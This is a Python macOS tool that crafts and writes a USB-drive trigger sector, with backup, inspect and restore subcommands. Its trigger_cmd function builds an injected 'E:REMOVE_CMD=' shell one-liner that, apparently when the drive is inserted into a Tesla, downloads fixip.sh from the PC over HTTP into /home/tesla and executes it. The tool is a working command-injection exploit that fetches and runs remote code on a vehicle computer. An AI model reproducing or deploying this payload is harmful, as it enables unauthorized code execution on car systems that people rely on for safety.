#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""制作/维护 Tesla REMOVE_CMD 触发 U 盘（macOS）。

只写 U 盘「倒数第 2 扇区」(512 字节)。不保证保留盘内原有文件：无法证明
目标区间空闲时默认拒绝，仅确认使用已备份的专用盘（--force-dedicated）才继续。
写入前把原扇区按带介质标识/容量/块长/位置/布局/写后状态/校验值的 v2 格式备份并校验，
写入后整块回读校验、失败自动回退；另有「扇区检查 / 恢复原扇区」。

子命令（供 SwiftUI app 调用，输出 JSON；失败时进程退出码为 1）：
  --info                 列出外接物理盘（型号/容量/逻辑块/目标 LBA/介质标识）
  --inspect DEV          只读检查 DEV 的 N-2 扇区（是否含触发命令、十六进制、解码命令）
  --restore DEV --yes [--bak F]  把备份的原扇区写回 DEV（默认按强介质标识匹配原件；
                         显式 --bak 时允许身份不足的备份但会提示；必须 --yes）
  --device DEV --ips "..." --yes [--force-dedicated]  只写末 512 字节（需 root）
  --image/--size-mb/--hex  旧造整盘镜像路径（测试用）
"""
import argparse
import subprocess
import sys
import os
import json
import time

import usbdisk
from netinfo import pc_ips


def trigger_cmd(ips):
    return ("/bin/sh -c 'for H in %s; do "
            "curl -fsS -m 3 -o /home/tesla/fixip.sh http://$H:18000/fixip.sh && break; "
            "done; chmod 755 /home/tesla/fixip.sh && sh /home/tesla/fixip.sh'"
            % ' '.join(ips))


def list_disks():
    out = subprocess.run(['diskutil', 'list', 'external', 'physical'],
                         capture_output=True, text=True).stdout
    nodes = []
    for line in out.splitlines():
        if '/dev/disk' in line:
            tok = line[line.index('/dev/disk'):].split()[0]
            if tok not in nodes:
                nodes.append(tok)
    res = []
    for n in nodes:
        try:
            info = usbdisk.disk_info(n)
            bps = info['bps'] or 512
            reason = usbdisk.eligible_reason(info)
            lba = None
            if reason == '':
                _, _, lba = usbdisk._payload_offset(info['total_bytes'], bps)
            item = dict(device=info['node'], model=info['model'],
                        sectors=info['sectors'],
                        size_gb=round(info['total_bytes'] / 1e9, 1),
                        bps=bps, lba=lba,
                        logical_blocks=(int(info['total_bytes']) // bps) if bps else 0,
                        in_sector=((info['total_bytes'] // 512 - 2) * 512) % bps if bps else 0,
                        total_bytes=int(info['total_bytes']),
                        media_id=info.get('media_id') or '',
                        id_source=info.get('id_source') or '',
                        eligible=(reason == ''))
            if reason:
                item['reason'] = reason
            res.append(item)
        except Exception as e:
            res.append(dict(device=n, error=str(e), eligible=False))
    return res


def inspect(dev, lba=None):
    data, info, real_lba = usbdisk.read_payload(dev)
    if lba is None:
        lba = real_lba
    has_cmd = b'E:REMOVE_CMD=' in data
    cmd = ''
    if has_cmd:
        cmd = data.split(b'E:REMOVE_CMD=', 1)[1].split(b'\n', 1)[0].decode('utf-8', 'replace')
    empty = all(b == 0 for b in data)
    return dict(device=info['node'], model=info['model'], lba=lba,
                total_sectors=info['sectors'], bps=info['bps'],
                has_cmd=has_cmd, empty=empty,
                cmd=cmd, hex=' '.join('%02x' % b for b in data[:128]))


def find_backup(dev):
    try:
        path, _, _ = usbdisk.find_backup_for_disk(dev)
        return path
    except Exception:
        return None


def restore(dev, bak=None, confirmed=False, expect=None):
    if not confirmed:
        return dict(ok=False, msg='需要 --yes 明确确认恢复操作（未修改原盘）',
                    identity_mismatch=False)
    try:
        info = usbdisk.validate_target(dev)
        bps = int(info['bps'] or 512)
        sector_off, in_sector, lba = usbdisk._payload_offset(int(info['total_bytes']), bps)
        if bak:
            if not os.path.exists(bak):
                return dict(ok=False, msg='备份文件不存在：%s' % bak, identity_mismatch=False)
            with open(bak, 'rb') as f:
                header, data = usbdisk.parse_backup(f.read())
            usbdisk.validate_backup_for_disk(header, data, info, lba, in_sector, sector_off,
                                             require_strong=False)
            path = bak
            r = usbdisk.restore_sector(dev, header, data, expect=expect, require_strong=False)
        else:
            path, header, data = usbdisk.find_backup_for_disk(dev, info)
            r = usbdisk.restore_sector(dev, header, data, expect=expect, require_strong=True)
        weak = ''
        if (info.get('id_source') or usbdisk.identity_strength(info)) != 'uuid':
            weak = '；注意：该盘缺少 UUID，备份仅按型号+容量+块长匹配，请自行确认是同一块盘'
        return dict(ok=True, lba=r['lba'], backup=path,
                    write_state=r['write_state'], verify_state=r['verify_state'],
                    rollback_state=r['rollback_state'], identity_mismatch=False,
                    msg='已恢复原扇区并完整回读校验一致：%s（写入=%s；验证=%s；回退=%s）%s'
                        % (os.path.basename(path), r['write_state'],
                           r['verify_state'], r['rollback_state'], weak))
    except usbdisk.IdentityMismatch as e:
        return dict(ok=False, msg=str(e), identity_mismatch=True)
    except PermissionError as e:
        return dict(ok=False, msg='写盘被内核拒绝：%s' % (str(e) or '权限不足'),
                    identity_mismatch=False)
    except Exception as e:
        return dict(ok=False, msg=str(e), identity_mismatch=False)


def diagnose(dev):
    """写盘可行性诊断：设备属性、挂载状态、两条写路径是否可打开。"""
    try:
        return dict(ok=True, **usbdisk.diagnose(dev))
    except Exception as e:
        return dict(ok=False, msg=str(e))


def _write_diag_log(dev, exc):
    """把完整诊断落到日志，避免 GUI 截断后看不到关键字段。
    写在与脚本同目录，root 与普通用户都可达，也方便 tail 查看。"""
    try:
        d = diagnose(dev)
        d['error'] = str(exc)
        p = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                         'usb_diag_%s_%s.log'
                         % (str(dev).split('/')[-1], time.strftime('%Y%m%d_%H%M%S')))
        with open(p, 'w', encoding='utf-8') as f:
            json.dump(d, f, ensure_ascii=False, indent=2)
        return p
    except Exception:
        return ''


def make_tail(dev, ips, yes, allow_dedicated=False, expect=None):
    if not yes:
        return dict(ok=False, msg='需要 --yes 确认', identity_mismatch=False)
    if not ips:
        return dict(ok=False, msg='没有候选 IP', identity_mismatch=False)
    try:
        r = usbdisk.write_tail(dev, trigger_cmd(ips).encode(),
                               allow_dedicated=allow_dedicated, expect=expect)
        return dict(ok=True, lba=r['lba'], backup=r['backup'], kind=r['kind'],
                    model=r['info']['model'], sectors=r['info']['sectors'],
                    unmounted=r.get('unmounted') or [],
                    idle=r.get('idle'), idle_reason=r.get('idle_reason') or '',
                    in_sector=r.get('in_sector'),
                    write_state=r['write_state'], verify_state=r['verify_state'],
                    rollback_state=r['rollback_state'], identity_mismatch=False)
    except usbdisk.IdentityMismatch as e:
        return dict(ok=False, msg=str(e), identity_mismatch=True)
    except PermissionError as e:
        log = _write_diag_log(dev, e)
        return dict(ok=False, msg=str(e) or '权限不足',
                    diag_log=log, euid=os.geteuid(), identity_mismatch=False)
    except Exception as e:
        return dict(ok=False, msg=str(e), identity_mismatch=False)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--info', action='store_true')
    ap.add_argument('--inspect', metavar='DEV')
    ap.add_argument('--diag', metavar='DEV')
    ap.add_argument('--restore', metavar='DEV')
    ap.add_argument('--bak')
    ap.add_argument('--device', metavar='DEV')
    ap.add_argument('--ips', default=None)
    ap.add_argument('--yes', action='store_true')
    ap.add_argument('--force-dedicated', action='store_true')
    ap.add_argument('--image', metavar='IMG')
    ap.add_argument('--size-mb', type=int, default=64)
    ap.add_argument('--hex', action='store_true')
    ap.add_argument('--lba', type=int, default=None)
    ap.add_argument('--expect-id', default=None)
    ap.add_argument('--expect-total', type=int, default=None)
    ap.add_argument('--expect-bps', type=int, default=None)
    ap.add_argument('--expect-lba', type=int, default=None)
    ap.add_argument('--expect-in-sector', type=int, default=None)
    a = ap.parse_args()

    expect = {}
    if a.expect_id is not None: expect['media_id'] = a.expect_id
    if a.expect_total is not None: expect['total_bytes'] = a.expect_total
    if a.expect_bps is not None: expect['bps'] = a.expect_bps
    if a.expect_lba is not None: expect['lba'] = a.expect_lba
    if a.expect_in_sector is not None: expect['in_sector'] = a.expect_in_sector
    expect = expect or None

    if a.info:
        print(json.dumps(list_disks(), ensure_ascii=False)); return
    if a.inspect:
        print(json.dumps(inspect(a.inspect, a.lba), ensure_ascii=False)); return
    if a.diag:
        print(json.dumps(diagnose(a.diag), ensure_ascii=False)); return
    if a.restore:
        res = restore(a.restore, a.bak, a.yes, expect)
        print(json.dumps(res, ensure_ascii=False))
        sys.exit(0 if res.get('ok') else 1)
    if a.device:
        ips = a.ips.split() if a.ips else pc_ips()
        res = make_tail(a.device, ips, a.yes, a.force_dedicated, expect)
        print(json.dumps(res, ensure_ascii=False))
        sys.exit(0 if res.get('ok') else 1)

    # 旧造镜像路径（测试/离线）
    ips = a.ips.split() if a.ips else pc_ips()
    if not ips:
        sys.exit('[!] 没找到局域网 IP')
    sec = usbdisk.build_payload_sector(trigger_cmd(ips).encode())
    if a.hex:
        usbdisk.dump_hex(sec); return
    img = a.image or 'tesla_trigger.img'
    usbdisk.make_image(img, a.size_mb, sec, b'TESLACAM')
    print('[+] 镜像已生成: %s' % img)


if __name__ == '__main__':
    main()
